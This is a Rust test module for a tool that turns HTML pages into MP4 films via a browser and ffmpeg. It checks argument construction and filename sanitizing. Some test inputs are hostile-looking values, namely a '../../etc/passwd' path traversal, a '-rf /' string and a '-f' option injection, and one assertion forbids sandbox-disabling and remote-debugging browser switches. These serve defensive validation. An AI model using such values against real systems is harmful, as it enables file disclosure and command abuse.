            "--force-color-profile=srgb",
        ] {
            assert!(args.iter().any(|a| a == want), "{want}");
        }
        // The address is the last word, and the only one that is not a switch.
        assert_eq!(args.last().unwrap(), "file:///tmp/f/sheet-0.html");
        assert_eq!(args.iter().filter(|a| !a.starts_with("--")).count(), 1);
        assert!(!args.iter().any(|a| a.contains("no-sandbox") || a.contains("remote-debugging") || a.contains("disable-web-security")));
    }

    #[test]
    fn writes_a_path_as_an_address() {
        assert_eq!(file_url("/tmp/hark-film-1/sheet-0.html"), "file:///tmp/hark-film-1/sheet-0.html");
        assert_eq!(file_url("/Users/ana maria/T/é#1?.html"), "file:///Users/ana%20maria/T/%C3%A9%231%3F.html");
    }

    #[test]
    fn asks_ffmpeg_for_a_film_any_player_opens() {
        let args = ffmpeg_args(24, 1280, 720, "/Users/ana/.hark/exports/launch.mp4").unwrap();
        let has = |pair: [&str; 2]| args.windows(2).any(|w| w[0] == pair[0] && w[1] == pair[1]);
        assert!(has(["-f", "rawvideo"]) && has(["-pixel_format", "rgb24"]) && has(["-video_size", "1280x720"]) && has(["-framerate", "24"]) && has(["-i", "pipe:0"]));
        assert!(has(["-c:v", "libx264"]) && has(["-pix_fmt", "yuv420p"]) && has(["-movflags", "+faststart"]));
        // What is read comes before the input, what is written after it, the file last.
        let input = args.iter().position(|a| a == "-i").unwrap();
        assert!(args.iter().position(|a| a == "-framerate").unwrap() < input);
        assert!(args.iter().position(|a| a == "-c:v").unwrap() > input);
        assert_eq!(args.last().unwrap(), "/Users/ana/.hark/exports/launch.mp4");
        assert!(args.iter().any(|a| a == "-y") && args.iter().any(|a| a == "-an"));
        // Odd sides, and a destination that is not a whole .mp4 path (an option, another kind of file).
        assert!(ffmpeg_args(24, 1281, 720, "/x/a.mp4").is_err());
        assert!(ffmpeg_args(24, 1280, 0, "/x/a.mp4").is_err());
        assert!(ffmpeg_args(24, 1280, 720, "-f").is_err());
        assert!(ffmpeg_args(24, 1280, 720, "a.mp4").is_err());
        assert!(ffmpeg_args(24, 1280, 720, "/x/a.sh").is_err());
    }

    #[test]
    fn names_the_film_after_the_page() {
        assert_eq!(film_file("Webhooks 2.0 · the launch in 30 seconds"), "webhooks-2-0-the-launch-in-30-seconds.mp4");
        assert_eq!(film_file("../../etc/passwd"), "etc-passwd.mp4");
        assert_eq!(film_file("-rf /"), "rf.mp4");
        assert_eq!(film_file(""), "pagina.mp4");
    }
}
